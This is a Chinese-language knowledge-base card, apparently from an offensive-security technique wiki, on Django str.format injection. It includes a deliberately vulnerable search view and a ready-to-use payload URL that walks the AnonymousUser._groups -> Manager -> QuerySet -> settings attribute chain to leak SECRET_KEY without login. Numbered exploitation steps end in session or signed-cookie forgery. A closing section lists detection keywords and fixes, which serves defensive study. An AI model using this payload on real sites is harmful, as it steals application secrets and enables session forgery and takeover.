---
id: web-python-ssti-django-str-format-anonymoususer-groups-manager-queryset-settings-secret-key
title: Django str.format 注入无登录读 SECRET_KEY 的另一属性链：{user._groups.__class__.__base__.__init__.__globals__[QuerySet].__init__.__globals__[settings].SECRET_KEY}——AnonymousUser._groups(EmptyManager)→Manager→manager.py 的 QuerySet→query.py 的 settings
type: scenario
domain: web
path: web/python/ssti
technique: django-format-injection-anonymoususer-groups-queryset-settings-secret-key
tags:
- python
- django
- format-string
- secret-key
- ssti
- attribute-chain
- credential-leak
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1461
  verified_at: '2026-12-21T07:15:20+08:00'
  notes: 已对照原文核对；测试视图、AnonymousUser._groups(EmptyManager)→Manager→manager.py 的 QuerySet→query.py 的 settings 属性链与截图实测回显一致；仅到 SECRET_KEY 泄露原语，未含 pickle 会话段。
url: /docs/web/python/ssti/web-python-ssti-django-str-format-anonymoususer-groups-manager-queryset-settings-secret-key/
draft: false
kb_aliases:
- Django 格式化字符串 AnonymousUser 链
- user._groups EmptyManager QuerySet settings
- Django format 注入 SECRET_KEY 另一 payload
- AnonymousUser _groups 属性链
- SECRET_KEY 无登录泄露
---

# 一句话结论

Django 视图把用户输入拼进 `.format(user=request.user)` 的格式串时（格式化字符串注入），匿名状态下 `user` 是 `AnonymousUser` 实例；用 `{user._groups.__class__.__base__.__init__.__globals__[QuerySet].__init__.__globals__[settings].SECRET_KEY}` 这条属性链——AnonymousUser 的 `_groups`(EmptyManager) → `__class__`(EmptyManager) → `__base__`(Manager) → `__init__.__globals__`（manager.py 全局里有 `QuerySet`）→ `[QuerySet]` → `__init__.__globals__`（query.py 顶部 import 了 `settings`）→ `[settings]` → `SECRET_KEY`——可在未登录下读出 Django SECRET_KEY（原文 8000 端口 /search 实测页面直接返回了密钥）。

# 原理

- **入口**：测试视图 `template = 'Hello {user}, This is your search: ' + request.GET.get('keyword'); return HttpResponse(template.format(user=request.user))`——用户输入拼在格式串尾部，`str.format` 会对其中的 `{...}` 求值（支持属性访问 `.` 与下标 `[]`），不需要下划线过滤/模板沙箱。
- **匿名用户的对象图（原文跟踪）**：未登录时 `request.user` 是 `AnonymousUser` 实例；`AnonymousUser._groups = EmptyManager(Group)`（`_groups` 是类属性）。`EmptyManager` 定义在 `django/db/models/manager.py` 并 `from django.db.models.query import QuerySet`（模块全局持有 `QuerySet`）；`EmptyManager(Manager)` 的 `__base__` 是 `Manager`，`Manager.__init__.__globals__` 即 manager.py 的全局字典。
- **从 manager.py 到 query.py**：`Manager.__init__.__globals__[QuerySet]` 取到 QuerySet 类；`QuerySet.__init__.__globals__` 是 query.py 的全局字典，其顶部 `from django.conf import settings`，于是 `[...][settings]` 即 Django settings 对象，`.SECRET_KEY` 即配置里的密钥（`str.format` 的字段名里 `[settings]` 用对象本身作为下标键）。
- **为什么用这条链**：与 `{user.__class__.__init__.__globals__[settings].SECRET_KEY}` 这类直接链相比，走 `_groups` → EmptyManager → Manager → QuerySet 逐层 `__globals__` 更“像继承链”，当直接类的 globals 里没有 settings 或受限时可作替代；原文还提到有登录态时 `user` 是具体用户模型实例，链条同理可构造。
- **拿到 SECRET_KEY 的意义**：Django 的签名/会话都依赖它（session 伪造、signed cookie、密码重置 token 等，见关联卡）。

# 触发条件

- Django 视图把用户可控字符串拼进 `str.format(...)` 的格式串（或对用户输入做 format 求值）。
- 未登录（`AnonymousUser`）或可控 `user` 对象；Django 版本中 AnonymousUser 带 `_groups = EmptyManager(Group)`（原文环境如此）。
- 响应回显 format 结果（或报错中带出）。

# 利用步骤

1. 找到 format 注入点（如 `?keyword={...}` 回显在响应中）。
2. 逐层验证：`{user._groups}` → `{user._groups.__class__}` → ... → `{user._groups.__class__.__base__.__init__.__globals__[QuerySet]}` → `{...QuerySet].__init__.__globals__[settings]}`。
3. 读 `SECRET_KEY`：`{user._groups.__class__.__base__.__init__.__globals__[QuerySet].__init__.__globals__[settings].SECRET_KEY}`。
4. 用 SECRET_KEY 继续（如伪造 session / signed cookie）。

# PoC

```text
# 原文测试视图
def search(request):
    template = 'Hello {user}, This is your search: ' + request.GET.get('keyword')
    return HttpResponse(template.format(user=request.user))

# 无登录读取 SECRET_KEY
http://<target>:8000/search?keyword={user._groups.__class__.__base__.__init__.__globals__[QuerySet].__init__.__globals__[settings].SECRET_KEY}
# 响应：Hello AnonymousUser, This is your search: <50 位 SECRET_KEY 值>
```

# 变体与关联

- [[web-python-deserialization-django-format-injection-secret-key-pickle-session-rce]]：同技法（Django str.format 注入读 SECRET_KEY）→ signed_cookies PickleSerializer session 伪造 RCE 的完整链卡（其 payload 为 `{user.__class__.__init__.__globals__[settings].SECRET_KEY}` 等短链）。
- [[web-python-ssti-str-format-double-format-dict-leak-flask-secret]]：str.format 二次格式化泄露 Flask secret_key 的同类。
- [[web-python-ssti-django-model-meta-settings-secret-key-leak]]：Django 模板注入经模型元数据链读 SECRET_KEY（模板沙箱下的另一路径）。
- [[binary-pwn-sandbox-escape-python-inheritance-chain-subclasses-globals-builtins-eval]]：同文「继承链」对象图遍历（`__subclasses__`/`__globals__`）的 pyjail 沙盒逃逸卡。
- 变体：换 `user._groups.__class__.__mro__` 索引、经 `EmptyManager.__init__.__globals__` 等；有登录态时对 `user` 实例类继续 `__init__.__globals__` 找 settings。

# 检测与防御

- 检测：请求参数里出现 `{user.`、`__globals__`、`__init__`、`__base__`、`settings`、`SECRET_KEY` 等；模板字符串拼接后 `format()` 的用法（代码审计）。
- 防御：不要对包含用户输入的字符串调用 `str.format`（用 f-string 固定模板或先转义 `{`/`}` 为 `{{`/`}}`）；对回显的输入做花括号转义/过滤；SECRET_KEY 定期轮换并避免泄露；Django 升级。
